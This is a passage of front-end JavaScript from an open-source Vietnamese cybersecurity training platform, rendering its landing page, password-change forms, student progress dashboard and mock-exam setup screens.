      <div class="stack">${cs.map(c => `<div class="lp-crs"><span class="lp-crs-ic">${ic(c[0])}</span><div class="grow"><span class="xs" style="color:#616161">${c[1]}</span><strong>${c[2]}</strong><div class="bar ok"><i style="width:${c[3] / c[4] * 100}%"></i></div></div><b>${c[3]}/${c[4]}</b></div>`).join('')}</div>
     </div>
     <div class="lp-toast"><span class="lp-crs-ic">${ic('bell')}</span><div><strong>Giảng viên đã trả lời câu hỏi của bạn</strong><span>"Thử lọc log theo IP nguồn trước nhé."</span></div></div>
    </div></div>`;
}
function landingDefault() {
  return {
    freeTag: 'Mã nguồn mở', eyebrow: 'Nền tảng đào tạo An Toàn Thông Tin',
    title: 'Học tấn công để phòng thủ tốt hơn.',
    lead: 'cyberEdu kết hợp khóa học có lộ trình, thi thử, lab và CTF mô phỏng với Đấu trường, nơi Red Team và Blue Team đối đầu theo thời gian thực.',
    cta1: 'Đăng ký bằng mã lớp',
    stats: [['2', 'khóa học'], ['41', 'module'], ['910', 'câu hỏi luyện tập'], ['550', 'flashcard'], ['24', 'nhiệm vụ lab'], ['4', 'kịch bản Đấu trường']].map(s => ({ num: s[0], label: s[1] })),
    progHead: { kicker: 'Chương trình', title: 'Hai khóa học, một đấu trường', sub: 'Học cách tấn công có đạo đức, học cách phòng thủ chủ động, rồi dùng cả hai trong Đấu trường.' },
    progs: LP_PROGS.map(p => ({ ic: p.ic, name: p.name, lead: p.lead, d: p.d, tags: p.tags.slice(), foot: p.foot })),
    featHead: { kicker: 'Cách học', title: 'Học có lộ trình, có thực hành', sub: 'Mỗi phần lý thuyết đều đi kèm bài để bạn tự tay làm và tự kiểm tra.' },
    feats: LP_FEAT.map(f => ({ ic: f[0], title: f[1], text: f[2], tag: f[3] })),
    faqHead: { kicker: 'Hỏi đáp', title: 'Câu hỏi thường gặp', sub: '' },
    faq: LP_FAQ.map(f => ({ q: f[0], a: f[1] })),
    heroImg: '', css: '', html: ''
  };
}
function landingCfg() { loadHome(); return (HOMEC && HOMEC.landing) ? HOMEC.landing : landingDefault(); }
function vLanding() {
  const L = landingCfg();
  return `<div class="lp">
  ${L.css ? `<style>${L.css}</style>` : ''}
  <header class="lp-nav"><div class="lp-in">
    ${logo()}
    <nav class="lp-links" aria-label="Mục trang">
      <button data-act="lpgo" data-to="lp-prog">Chương trình</button><button data-act="lpgo" data-to="lp-who">Dành cho ai</button><button data-act="lpgo" data-to="lp-feat">Cách học</button><button data-act="lpgo" data-to="lp-faq">Hỏi đáp</button>
    </nav>
    <div class="row lp-nav-cta"><button class="icon-btn" data-act="theme" aria-label="Đổi giao diện sáng tối">${ic('moon')}</button><a class="btn ghost" href="#/dang-nhap">Đăng nhập</a><a class="btn lp-hide-sm" href="#/dang-ky">Đăng ký</a></div>
  </div></header>

  <section class="lp-hero"><div class="lp-in lp-hero-grid">
    <div class="lp-hero-t">
      <span class="lp-eyebrow">${L.freeTag ? `<span class="lp-free-tag">${esc(L.freeTag)}</span> ` : ''}${esc(L.eyebrow)}</span>
      <h1>${esc(L.title)}</h1>
      <p class="lp-lead">${esc(L.lead)}</p>
      <div class="row lp-cta"><a class="btn lp-btn-lg" href="#/dang-ky">${esc(L.cta1)} ${ic('arrow')}</a><button class="btn lp-btn-lg lp-btn-outline" data-act="lpgo" data-to="lp-prog">Xem chương trình</button></div>
      <p class="lp-note">Đã có tài khoản? <a href="#/dang-nhap" style="color:inherit">Đăng nhập</a></p>
    </div>
    ${L.heroImg ? `<div class="lp-hero-img"><img src="${esc(L.heroImg)}" alt=""></div>` : lpPreview()}
  </div></section>

  <section class="lp-stats" aria-label="Con số"><div class="lp-in lp-stats-grid">${L.stats.map(s => `<div><strong>${esc(s.num)}</strong><span>${esc(s.label)}</span></div>`).join('')}</div></section>

  <section class="lp-sec" id="lp-prog"><div class="lp-in">
    <div class="lp-head"><span class="lp-kicker">${esc(L.progHead.kicker)}</span><h2>${esc(L.progHead.title)}</h2><p class="lp-sub">${esc(L.progHead.sub)}</p></div>
    <div class="lp-progs">${L.progs.map((p, i) => `<article class="lp-prog lp-prog-${i}"><span class="lp-ic">${ic(p.ic)}</span><h3>${esc(p.name)}</h3><p class="lp-prog-lead">${esc(p.lead)}</p><p>${esc(p.d)}</p>
      <ul class="lp-chips">${(p.tags || []).map(t => `<li>${esc(t)}</li>`).join('')}</ul><span class="lp-tag">${esc(p.foot)}</span></article>`).join('')}</div>
  </div></section>

  <section class="lp-sec lp-alt" id="lp-who"><div class="lp-in">
    <div class="lp-head"><span class="lp-kicker">Dành cho ai</span><h2>Cho lớp học và cho người tự học</h2></div>
    <div class="lp-who">
      <article><span class="lp-ic">${ic('users')}</span><h3>Trường học và tổ chức</h3><p>Tự cài đặt, mở lớp cho sinh viên hoặc nhân sự. Giảng viên theo dõi tiến độ từng người, biết ai cần kèm thêm.</p>
        <ul class="lp-teach-list"><li>${ic('cls')}Lớp riêng cho từng nhóm, ghi danh theo khóa</li><li>${ic('chart')}Tiến độ, điểm thi thử và bài làm của từng học viên</li><li>${ic('trophy')}Xếp hạng theo khóa để tạo động lực học đều</li></ul></article>
      <article><span class="lp-ic">${ic('book')}</span><h3>Cộng đồng tự học</h3><p>Học theo tốc độ của mình, thực hành ngay trên trình duyệt, hỏi giảng viên dưới từng bài.</p>
        <ul class="lp-teach-list"><li>${ic('play')}Bài giảng video ngắn, xem trên mọi thiết bị</li><li>${ic('msg')}Đặt câu hỏi ngay dưới video, có thông báo khi được trả lời</li><li>${ic('check')}Không cần cài máy ảo hay công cụ</li></ul></article>
    </div>
  </div></section>

  <section class="lp-sec lp-alt" id="lp-feat"><div class="lp-in">
    <div class="lp-head"><span class="lp-kicker">${esc(L.featHead.kicker)}</span><h2>${esc(L.featHead.title)}</h2><p class="lp-sub">${esc(L.featHead.sub)}</p></div>
    <div class="lp-feat">${L.feats.map(f => `<article><span class="lp-ic">${ic(f.ic)}</span><h3>${esc(f.title)}</h3><p>${esc(f.text)}</p><span class="lp-tag">${esc(f.tag)}</span></article>`).join('')}</div>
  </div></section>

  <section class="lp-sec"><div class="lp-in">
    <div class="lp-head"><span class="lp-kicker">Bắt đầu</span><h2>Ba bước để vào học</h2></div>
    <ol class="lp-steps">
      <li><span>1</span><h3>Nhận mã lớp</h3><p>Giảng viên gửi cho bạn mã của lớp đang mở.</p></li>
      <li><span>2</span><h3>Tạo tài khoản</h3><p>Nhập mã lớp, họ tên, tên đăng nhập và mật khẩu. Xong trong một phút.</p></li>
      <li><span>3</span><h3>Học theo lộ trình</h3><p>Học từng module, làm lab, thi thử và theo dõi tiến độ của mình.</p></li>
    </ol>
  </div></section>

  <section class="lp-sec lp-alt" id="lp-faq"><div class="lp-in lp-faq-wrap">
    <div><span class="lp-kicker">${esc(L.faqHead.kicker)}</span><h2>${esc(L.faqHead.title)}</h2></div>
    <div class="lp-faq">${L.faq.map(f => `<details><summary>${esc(f.q)}</summary><p>${esc(f.a)}</p></details>`).join('')}</div>
  </div></section>

  ${L.html ? `<section class="lp-sec lp-custom"><div class="lp-in">${L.html}</div></section>` : ''}

  <section class="lp-final"><div class="lp-in">
    <h2>Bắt đầu học ngay hôm nay</h2><p>Ethical Hacking, Proactive Defense và Đấu trường (Cyber Range).</p>
    <div class="row lp-cta"><a class="btn lp-btn-lg lp-btn-white" href="#/dang-ky">Đăng ký bằng mã lớp ${ic('arrow')}</a><a class="btn lp-btn-lg lp-btn-outline" href="#/dang-nhap">Tôi đã có tài khoản</a></div>
  </div></section>

  <footer class="lp-foot"><div class="lp-in">
    ${logo()}
    <p>cyberEdu: nền tảng mã nguồn mở đào tạo An Toàn Thông Tin. Chỉ thực hành trên hệ thống bạn được phép kiểm thử.</p>
  </div></footer>
  </div>`;
}
function pwFields(prefix) {
  return `<label class="field" for="${prefix}-c">Mật khẩu hiện tại<input type="password" id="${prefix}-c" autocomplete="current-password" required></label>
   <label class="field" for="${prefix}-n">Mật khẩu mới<span class="hint">Ít nhất 8 ký tự</span><input type="password" id="${prefix}-n" autocomplete="new-password" minlength="8" required></label>
   <label class="field" for="${prefix}-r">Nhập lại mật khẩu mới<input type="password" id="${prefix}-r" autocomplete="new-password" required></label>`;
}
let pwErr = '';
function vForceChange() {
  return `<div class="auth"><section class="auth-hero">${logo()}
    <div class="stack loose"><h1>Chào ${esc(ME.name)}</h1><p class="lead">Mật khẩu bạn đang dùng là mật khẩu tạm do giảng viên cấp. Đặt mật khẩu riêng trước khi vào học.</p></div><span></span></section>
   <main class="auth-main"><div class="auth-card"><div class="stack tight"><h1>Đặt mật khẩu mới</h1><p class="muted">Đăng nhập với tên <strong>${esc(ME.username)}</strong>.</p></div>
    ${pwErr ? `<div class="err" role="alert">${esc(pwErr)}</div>` : ''}
    <form data-form="pw" data-p="fc">${pwFields('fc')}<button class="btn">Lưu và tiếp tục</button></form>
    <button class="btn ghost" data-act="logout">Đăng xuất</button></div></main></div>`;
}
function pwModal() {
  MODAL = { html: `<div class="row between"><h2>Đổi mật khẩu</h2><button class="icon-btn" data-act="modalclose" aria-label="Đóng">${ic('x')}</button></div>
    <form data-form="pw" data-p="pm" class="stack">${pwFields('pm')}<div class="row"><button class="btn">Lưu mật khẩu</button><button type="button" class="btn ghost" data-act="modalclose">Hủy</button></div></form>` };
  render(); const f = $('#pm-c'); if (f) f.focus();
}

/* ---------- tổng quan học viên ---------- */
function modBars(list, opts) {
  opts = opts || {};
  let rows = list.slice(); if (opts.sort === 'acc') rows.sort((a, b) => (a.n ? a.right / a.n : 2) - (b.n ? b.right / b.n : 2));
  return `<div class="mods">${rows.map(x => { const p = x.n ? pct(x.right, x.n) : null;
    return `<div class="mod ${x.n ? '' : 'none'}"><span class="lbl" title="M${x.m}. ${esc(x.name)}"><b>M${x.m}</b>${esc(x.name)}</span>${x.n ? bar(p) : '<div class="bar"></div>'}<span class="val small">${x.n ? p + '%' : '—'}${x.n ? ` <span class="muted xs">${x.right}/${x.n}</span>` : ''}</span></div>`; }).join('')}</div>`;
}
let ACC_BY = 'dom';
function domRows(modList) { // modList: [{m, right, n}]
  const by = Object.fromEntries(modList.map(x => [x.m, x]));
  return DOMS.map(d => { let r = 0, n = 0; d.mods.forEach(m => { if (by[m]) { r += by[m].right; n += by[m].n; } }); return { d, right: r, n }; });
}
function domBars(modList) {
  return `<div class="mods">${domRows(modList).map(({ d, right, n }) => { const p = n ? pct(right, n) : null;
    return `<div class="mod dom ${n ? '' : 'none'}"><span class="lbl" title="${esc(d.name)}"><b>D${d.id}</b>${esc(d.vi)} <span class="xs muted">· ${d.w}% đề</span></span>${n ? bar(p) : '<div class="bar"></div>'}<span class="val small">${n ? p + '%' : '—'}${n ? ` <span class="muted xs">${right}/${n}</span>` : ''}</span></div>`; }).join('')}</div>`;
}
function bpEstimate(modList) { let sum = 0, cover = 0; domRows(modList).forEach(({ d, right, n }) => { if (n) { sum += d.w * right / n; cover += d.w; } }); return cover ? { p: Math.round(sum / cover * 100), cover } : null; }
function accCard(title, sub, modList, opts) {
  opts = opts || {}; const has = modList.some(x => x.n), est = bpEstimate(modList);
  return `<section class="card"><div class="card-h"><div><h2>${title}</h2>${sub ? `<p class="small muted">${sub}</p>` : ''}</div>
    <div class="seg" role="group" aria-label="Xem theo">${[['dom', 'Theo domain'], ['mod', 'Theo module']].map(o => `<button data-act="accby" data-v="${o[0]}" aria-pressed="${ACC_BY === o[0]}">${o[1]}</button>`).join('')}</div></div>
    ${!has ? `<div class="empty">${opts.empty || 'Chưa có dữ liệu.'}</div>` : (ACC_BY === 'dom' ? domBars(modList) : modBars(modList, { sort: opts.sort }))}
    ${has ? `<div class="row between" style="margin-top:14px">${legend()}${est ? `<span class="small">Ước tính theo blueprint: <strong class="num" style="color:var(--${tone(est.p)})">${est.p}%</strong>${est.cover < 100 ? ` <span class="xs muted">(mới phủ ${est.cover}% đề)</span>` : ''}</span>` : ''}</div>` : ''}</section>`;
}
const legend = () => `<div class="legend"><span><i class="c-ready"></i>≥ 80%</span><span><i class="c-study"></i>60–79%</span><span><i class="c-help"></i>< 60%</span></div>`;
function myModules(ov) {
  const m = ov.stats.mods; return MODS.map((name, i) => ({ m: i + 1, name, right: (m[i + 1] || [0, 0])[0], n: (m[i + 1] || [0, 0])[1] }));
}
/* ---------- thành phần số liệu (theo skill dataviz) ---------- */
// Sparkline: đường 2px, điểm r>=4 có viền màu nền 2px, vùng hit 24px mỗi điểm, đường mốc 70% để đối chiếu.
function sparkline(pts) {
  const W = 360, H = 84, px = 8, top = 10, bot = 6;
  const x = i => pts.length === 1 ? W / 2 : px + i * (W - px * 2) / (pts.length - 1), y = v => top + (100 - v) / 100 * (H - top - bot);
  const line = pts.map((d, i) => `${x(i).toFixed(1)},${y(d.p).toFixed(1)}`).join(' ');
  return `<svg class="spark" viewBox="0 0 ${W} ${H}" role="img" aria-label="Điểm ${pts.length} bài thi gần nhất: ${pts.map(d => d.p + '%').join(', ')}">
    <line class="grid" x1="0" x2="${W}" y1="${y(0)}" y2="${y(0)}"/><line class="goal" x1="0" x2="${W}" y1="${y(70)}" y2="${y(70)}"/>
    <text x="${W}" y="${y(70) - 4}" text-anchor="end">70%</text>
    ${pts.length > 1 ? `<polygon class="ar" points="${x(0)},${y(0)} ${line} ${x(pts.length - 1)},${y(0)}"/><polyline class="ln" points="${line}"/>` : ''}
    ${pts.map((d, i) => `<circle class="pt" cx="${x(i)}" cy="${y(d.p)}" r="${i === pts.length - 1 ? 5 : 4}"/>`).join('')}
    ${pts.map((d, i) => `<rect class="hit" x="${x(i) - 12}" y="0" width="24" height="${H}" tabindex="0" data-tip="${d.p}%|Bài thi ${d.n} câu · ${esc(dt(d.t))}"/>`).join('')}</svg>`;
}
// Lịch 12 tuần: một sắc xanh, đậm dần theo số câu trả lời trong ngày (ngưỡng cố định để dễ đọc).
const ACT_BINS = [[1, 'a1', '1–9 câu'], [10, 'a2', '10–19'], [20, 'a3', '20–39'], [40, 'a4', '40+']];
function activity(ov) {
  const days = ov.days || {}, today = new Date((ov.today || new Date().toISOString().slice(0, 10)) + 'T00:00:00Z');
  const dow = (today.getUTCDay() + 6) % 7, start = new Date(today); start.setUTCDate(today.getUTCDate() - dow - 77);
  const key = d => d.toISOString().slice(0, 10), DL = ['T2', '', 'T4', '', 'T6', '', 'CN'];
  let cells = '';
  for (let r = 0; r < 7; r++) {
    cells += `<span class="dl">${DL[r]}</span>`;
    for (let w = 0; w < 12; w++) {
      const d = new Date(start); d.setUTCDate(start.getUTCDate() + w * 7 + r); const k = key(d), v = days[k];
      if (d > today) { cells += '<i class="fut"></i>'; continue; }
      const bin = v === undefined ? null : v === 0 ? ACT_BINS[0] : ACT_BINS.filter(b => v >= b[0]).pop();
      const label = d.toLocaleDateString('vi-VN', { weekday: 'short', day: '2-digit', month: '2-digit', timeZone: 'UTC' });
      cells += `<i class="${bin ? bin[1] : ''} ${k === key(today) ? 'today' : ''}" tabindex="0" data-tip="${v === undefined ? 'Không học' : v ? v + ' câu' : 'Lab, CTF, lộ trình'}|${esc(label)}"></i>`;
    }
  }
  let streak = 0; const d = new Date(today); if (days[key(d)] === undefined) d.setUTCDate(d.getUTCDate() - 1);
  while (days[key(d)] !== undefined) { streak++; d.setUTCDate(d.getUTCDate() - 1); }
  const total = Object.values(days).reduce((a, b) => a + b, 0), active = Object.keys(days).length;
  return { html: `<div class="act" role="img" aria-label="Lịch học 12 tuần: ${active} ngày có học, ${total} câu">${cells}</div>`, streak, total, active };
}
function nextSteps(ov) {
  const s = ov.stats, out = [], L = new Set(ov.progress.learned || []);
  if (s.ready != null && s.ready >= 80 && s.bpCover === 100) out.push({ ic: 'check', c: 'ok', t: 'Thử đề 100 câu như đề thật', s: 'Mức sẵn sàng đã từ 80%. Kiểm tra sức bền trong 2 giờ.', h: '#/thi-thu' });
  if (!s.exams) out.push({ ic: 'exam', c: '', t: 'Làm đề thi thử đầu tiên', s: '20 câu cả 20 module, rút theo tỷ trọng đề thật. Khoảng 24 phút.', h: '#/thi-thu' });
  const weak = DOMS.map((d, i) => ({ d, r: (s.doms || [])[i] ? s.doms[i][0] : 0, n: (s.doms || [])[i] ? s.doms[i][1] : 0 })).filter(x => x.n >= 3).sort((a, b) => a.r / a.n - b.r / b.n)[0];
  if (weak && weak.r / weak.n < 0.7) {
    const acc = m => s.mods[m] && s.mods[m][1] ? s.mods[m][0] / s.mods[m][1] : 2, pm = weak.d.mods.slice().sort((a, b) => acc(a) - acc(b))[0];
    out.push({ ic: 'target', c: 'bad', t: `Ôn D${weak.d.id}. ${weak.d.vi}`, s: `Bạn đúng ${pct(weak.r, weak.n)}%, domain này chiếm ${weak.d.w}% đề. Bắt đầu với M${pm}.`, h: `#/lo-trinh/${pm}`, m: pm });
  }
  const shown = new Set(out.map(o => o.m)), nx = RM.plan.flatMap(p => p[2]).find(m => !L.has(m) && !shown.has(m));
  if (nx) out.push({ ic: 'map', c: '', t: `Học M${nx}. ${RM.modules[nx].vi}`, s: `Lộ trình: đã học ${L.size}/20 module.`, h: `#/lo-trinh/${nx}` });
  if (s.flash && s.flash.kReview + s.flash.qReview > 0) out.push({ ic: 'cards', c: 'warn', t: `Ôn ${s.flash.kReview + s.flash.qReview} flashcard cần xem lại`, s: 'Quẹt lại những thẻ bạn chưa nhớ ở lần trước.', h: '#/flashcard' });
  else if (s.flash && s.flash.kKnown + s.flash.kReview === 0) out.push({ ic: 'cards', c: '', t: 'Thử Flashcard kiến thức', s: `${FLASH.length} thẻ thuật ngữ, đọc nhanh rồi quẹt.`, h: '#/flashcard' });
  if (ov.progress.lab.length < ov.totals.lab) out.push({ ic: 'term', c: '', t: 'Làm tiếp Lab terminal', s: `${ov.progress.lab.length}/${ov.totals.lab} nhiệm vụ đã xong.`, h: '#/lab' });
  if (s.exams) out.push({ ic: 'exam', c: '', t: 'Làm thêm một đề Thi 40 câu', s: 'Mức sẵn sàng tính trên 3 bài thi gần nhất.', h: '#/thi-thu' });
  return out.slice(0, 3);
}
const STATUS_IC = { ready: 'check', near: 'target', study: 'alert', help: 'alert', none: 'clock' };
const statusPillIc = s => `<span class="pill ${STATUS[s][1]}">${ic(STATUS_IC[s])}${STATUS[s][0]}</span>`;
function vHome() {
  if (!need('ov', loadOv)) return skeleton('Tổng quan');
  const ov = D.ov; if (!ov) return skeleton('Tổng quan');
  const s = ov.stats, tr = tierOf(s.xp.total), L = (ov.progress.learned || []).length, act = activity(ov), steps = nextSteps(ov), trend = ov.trend || [];
  const msg = s.ready == null ? 'Chưa có bài Thi nào từ 10 câu trở lên.' : s.ready >= 70 ? 'Đang ở mức đạt. Giữ phong độ và lấp domain còn yếu.' : `Còn ${70 - s.ready} điểm phần trăm nữa để chạm ngưỡng 70%.`;
  return `<div class="page">
   <div class="page-head"><div><h1>Chào ${esc(ME.name)}</h1><p class="sub">${esc(ME.className || '')} · ${new Date().toLocaleDateString('vi-VN', { weekday: 'long', day: 'numeric', month: 'numeric' })}</p></div><a class="btn" href="#/thi-thu">${ic('exam')}Làm đề thi thử</a></div>
   <div class="home-top">
    <section class="card hero-card">
     <div class="row between"><h2>Mức sẵn sàng thi</h2>${statusPillIc(s.status)}</div>
     <div class="hero-row"><span class="hero-num">${s.ready != null ? s.ready : '—'}${s.ready != null ? '<small>%</small>' : ''}</span>
      <div class="hero-meta"><span class="small">${msg}</span><span class="xs muted">Trung bình 3 bài Thi gần nhất từ 10 câu. Đề thật cần khoảng 70%.</span></div></div>
     ${trend.length ? `<div>${sparkline(trend)}<p class="xs muted" style="margin-top:4px">${trend.length} bài Thi gần nhất, bài mới nhất ở bên phải.</p></div>` : '<div class="empty" style="padding:18px">Làm bài Thi từ 10 câu để thấy xu hướng điểm.</div>'}
    </section>
    <section class="card"><div class="card-h"><h2>Bước tiếp theo</h2></div>
     <div class="next">${steps.map(x => `<a href="${x.h}"><span class="n-ic ${x.c}">${ic(x.ic)}</span><span class="grow"><strong>${esc(x.t)}</strong><span class="s">${esc(x.s)}</span></span><span class="go">${ic('arrow')}</span></a>`).join('')}</div></section>
   </div>
   <div class="tiles">
    <div class="tile"><span class="k">Ước tính theo blueprint</span><span class="v">${s.bp != null ? s.bp + '%' : '—'}</span><span class="d">${s.bp != null ? (s.bpCover < 100 ? `Mới phủ ${s.bpCover}% đề` : 'Đã phủ đủ 8 domain') : 'Chưa có dữ liệu'}</span></div>
    <div class="tile"><span class="k">Câu đã trả lời</span><span class="v">${s.answered.toLocaleString('vi-VN')}</span><span class="d">${s.answered ? `Đúng ${s.accuracy}% · ${s.attempts} lượt làm` : 'Chưa làm bài nào'}</span></div>
    <div class="tile"><span class="k">Lộ trình học</span><span class="v">${L}<small>/20</small></span>${bar(L * 5, 'ok')}<span class="d">module đã đánh dấu học</span></div>
    <div class="tile"><span class="k">Chuỗi ngày học</span><span class="v">${act.streak}<small> ngày</small></span><span class="d">${act.active} ngày có học trong 12 tuần</span></div>
    <div class="tile"><span class="k">Hạng</span><span class="v tier-inline">${badge(tr.i, 28)}<span style="font-size:1.15rem">${esc(tr.name)}</span></span><span class="d">${s.xp.total} XP${tr.next ? ` · còn ${tr.next[0] - s.xp.total} để lên ${esc(tr.next[1])}` : ''}</span></div>
   </div>
   <div class="split">
    ${accCard('Độ chính xác', 'Tính trên mọi câu bạn đã trả lời. Domain và tỷ trọng theo cấu trúc đề của khóa.', myModules(ov), { empty: 'Làm một đề thi thử để xem bạn mạnh, yếu ở đâu.' })}
    <div class="stack" style="gap:16px">
     <section class="card"><div class="card-h"><div><h2>Lịch học 12 tuần</h2><p class="small muted"><span class="num">${act.total}</span> câu trả lời trong ${act.active} ngày</p></div></div>${act.html}
      <div class="scale" style="margin-top:10px"><span>Ít</span>${ACT_BINS.map(b => `<i class="act-sw" style="background:var(--seq-${b[1].slice(1)})" title="${b[2]}"></i>`).join('')}<span>Nhiều (${ACT_BINS[3][2]} câu)</span></div></section>
     <section class="card"><div class="card-h"><h2>Bài làm gần đây</h2></div>${attemptList(ov.recent)}</section>
    </div></div></div>`;
}
function attemptList(list) {
  if (!list.length) return '<p class="small muted">Chưa có bài làm nào.</p>';
  return `<div class="list">${list.map(a => `<div><span class="feed-ic">${ic(a.mode === 'exam' ? 'exam' : 'target')}</span><div class="grow"><strong class="small">${a.mode === 'exam' ? 'Thi' : 'Luyện tập'} · ${a.n} câu${a.mod ? ' · M' + a.mod : ''}</strong><p class="xs muted">${dt(a.endedAt)}</p></div><span class="pill ${tone(a.pct)} num">${a.pct}%</span></div>`).join('')}</div>`;
}

/* ---------- thi thử ---------- */
let X = { phase: 'setup' }, XS = { n: '20', mode: 'exam', mod: '0' }, armed = false;
/* Khóa khác Proactive Defense có ngân hàng trắc nghiệm riêng (vd Ethical Hacking, file content/ethical-hacking/questions.js): cùng giao diện, API /api/qz/*, bài làm lưu riêng. */
const QZ = new Set(['ethical-hacking']);
const qzKey = id => 'qz:' + id;
const loadQz = id => () => api('qz/stats?course=' + encodeURIComponent(id));
function exCourse() { const c = curCourse(); return c && c.kind !== 'defense' && QZ.has(c.id) ? c.id : ''; }
const exApi = (path, body) => { const q = X.course || exCourse(); return api(q ? 'qz/' + path : 'exam/' + path, q ? Object.assign({ course: q }, body) : body); };
const exModName = m => { const q = X.course || exCourse(), R = q && (window.ROADMAPS || {})[q], st = q && D[qzKey(q)]; return q ? (R && R.modules[m] ? R.modules[m].en : st && st.names && st.names[m - 1] || 'Module ' + m) : MODS[m - 1]; };
function vExam() {
  if (X.phase !== 'setup' && (X.course || '') !== exCourse()) X = { phase: 'setup' };
  if (X.phase === 'run') return vExamRun();
  if (X.phase === 'result') return vExamResult();
  if (query.get('mod')) { XS.mod = query.get('mod'); XS.mode = 'practice'; XS.n = '10'; history.replaceState(null, '', '#/thi-thu'); query = new URLSearchParams(); }
  if (exCourse()) return vExamQz(exCourse());
  need('ov', loadOv); const ov = D.ov, total = ov ? ov.totals.questions : 60;
  return `<div class="page"><div class="page-head"><div><h1>Thi thử</h1><p class="sub">Mỗi câu được 72 giây; mốc đạt tham khảo là 70%. Điểm xếp hạng chỉ tính ở chế độ Thi; đề từ 20 câu được tính đủ.</p></div></div>
   <div class="split"><form class="card stack" data-form="exam"><h2>Tạo đề</h2>
    <div class="field">Chế độ<div class="seg" role="group" aria-label="Chế độ">${[['exam', 'Thi: chấm khi nộp'], ['practice', 'Luyện: xem đáp án ngay']].map(m => `<button type="button" data-act="xmode" data-v="${m[0]}" aria-pressed="${XS.mode === m[0]}">${m[1]}</button>`).join('')}</div></div>
    <div class="grid g2" style="gap:12px">
     <label class="field" for="ex-n">Số câu<select id="ex-n" data-chg="xs" data-k="n">${[['10', '10 câu'], ['20', '20 câu'], ['40', '40 câu'], ['100', '100 câu (đề đầy đủ)'], ['999', `Tất cả (${total} câu)`]].map(o => `<option value="${o[0]}" ${XS.n === o[0] ? 'selected' : ''}>${o[1]}</option>`).join('')}</select></label>
     <label class="field" for="ex-mod">Phạm vi<select id="ex-mod" data-chg="xs" data-k="mod"><option value="0">Cả 20 module</option>${MODS.map((m, i) => `<option value="${i + 1}" ${XS.mod === String(i + 1) ? 'selected' : ''}>M${i + 1}. ${esc(m)}</option>`).join('')}</select></label>
    </div>
    <p class="small muted">${XS.mode === 'exam' ? 'Có đồng hồ đếm ngược, hết giờ tự nộp. Kết quả và giải thích hiện sau khi nộp.' : 'Không giới hạn giờ. Chọn đáp án là thấy đúng sai và giải thích ngay. Không tính điểm xếp hạng nhưng vẫn ghi vào thống kê module.'}${XS.mod === '0' ? ' Đề cả 20 module được rút theo tỷ trọng 8 domain của đề thật (Endpoint 20%, Cloud/Wireless 15%, Prediction 15%...).' : ''}</p>
    <div><button class="btn">${ic('arrow')}Bắt đầu</button></div></form>
    <section class="card"><div class="card-h"><h2>Bài làm gần đây</h2></div>${ov ? attemptList(ov.recent) : '<p class="small muted">Đang tải…</p>'}</section></div></div>`;
}
function vExamQz(cid) {
  const st = need(qzKey(cid), loadQz(cid)) && D[qzKey(cid)]; if (!st) return skeleton('Thi thử');
  const E = st.exam, R = (window.ROADMAPS || {})[cid], nm = Math.max(Object.keys(R ? R.modules : {}).length || 20, (st.names || []).length, ...Object.keys(st.count).map(Number)), per = Math.round(E.minutes * 60 / E.questions);
  if (XS.mod !== '0' && !st.count[XS.mod]) XS.mod = '0';
  const head = `<div class="page-head"><div><h1>Thi thử</h1><p class="sub">Kỳ thi thật ${esc(E.code)} có ${E.questions} câu trong ${E.minutes / 60} giờ, ngưỡng đạt 60–85% tùy bộ đề; ở đây lấy ${E.pass}% làm mốc. Mỗi câu được khoảng ${per} giây.</p></div></div>`;
  if (!st.total) return `<div class="page">${head}<div class="card empty">Ngân hàng câu hỏi của khóa này đang được soạn. Khi giảng viên thêm câu hỏi, bạn sẽ luyện tập và thi thử được ở đây, theo từng module hoặc cả đề.<br><a href="#/lo-trinh">Trong lúc chờ, xem Lộ trình học</a></div></div>`;
  const ns = [['10', '10 câu'], ['20', '20 câu'], ['40', '40 câu'], [String(E.questions), `${E.questions} câu (như đề thật)`], ['999', `Tất cả (${st.total} câu)`]].filter((o, i, a) => Number(o[0]) < st.total || o[0] === '999');
  if (!ns.some(o => o[0] === XS.n)) XS.n = ns[0][0];
  return `<div class="page">${head}
   <div class="split"><form class="card stack" data-form="exam"><h2>Tạo đề</h2>
    <div class="field">Chế độ<div class="seg" role="group" aria-label="Chế độ">${[['exam', 'Thi: chấm khi nộp'], ['practice', 'Luyện: xem đáp án ngay']].map(m => `<button type="button" data-act="xmode" data-v="${m[0]}" aria-pressed="${XS.mode === m[0]}">${m[1]}</button>`).join('')}</div></div>
    <div class="grid g2" style="gap:12px">
     <label class="field" for="ex-n">Số câu<select id="ex-n" data-chg="xs" data-k="n">${ns.map(o => `<option value="${o[0]}" ${XS.n === o[0] ? 'selected' : ''}>${o[1]}</option>`).join('')}</select></label>
     <label class="field" for="ex-mod">Phạm vi<select id="ex-mod" data-chg="xs" data-k="mod"><option value="0">Cả ${nm} module</option>${Array.from({ length: nm }, (_, i) => i + 1).map(m => `<option value="${m}" ${XS.mod === String(m) ? 'selected' : ''} ${st.count[m] ? '' : 'disabled'}>M${m}. ${esc(exModName(m))} (${st.count[m] || 0} câu)</option>`).join('')}</select></label>
    </div>
    <p class="small muted">${XS.mode === 'exam' ? 'Có đồng hồ đếm ngược, hết giờ tự nộp. Kết quả và giải thích hiện sau khi nộp.' : 'Không giới hạn giờ. Chọn đáp án là thấy đúng sai và giải thích ngay.'}${XS.mod === '0' ? ' Đề cả khóa được rút theo tỷ trọng domain của đề thật.' : ''}</p>
    <div><button class="btn">${ic('arrow')}Bắt đầu</button></div></form>
    <section class="card"><div class="card-h"><h2>Bài làm gần đây</h2>${st.exams ? `<span class="pill ${tone(st.best)} num">Thi tốt nhất ${st.best}%</span>` : ''}</div>${attemptList(st.recent)}</section></div>
   ${qzModCard('Tỷ lệ đúng theo module', Object.keys(st.mods).map(Number).sort((a, b) => a - b).map(m => ({ m, right: st.mods[m][0], n: st.mods[m][1] })), 'Làm bài luyện tập hoặc thi thử để thấy điểm mạnh, điểm yếu theo module.')}</div>`;
}
function qzModCard(title, list, empty) {
  return `<section class="card" style="margin-top:16px"><div class="card-h"><h2>${title}</h2>${list.length ? legend() : ''}</div>${list.length ? `<div class="stack tight">${list.map(x => { const p = pct(x.right, x.n);
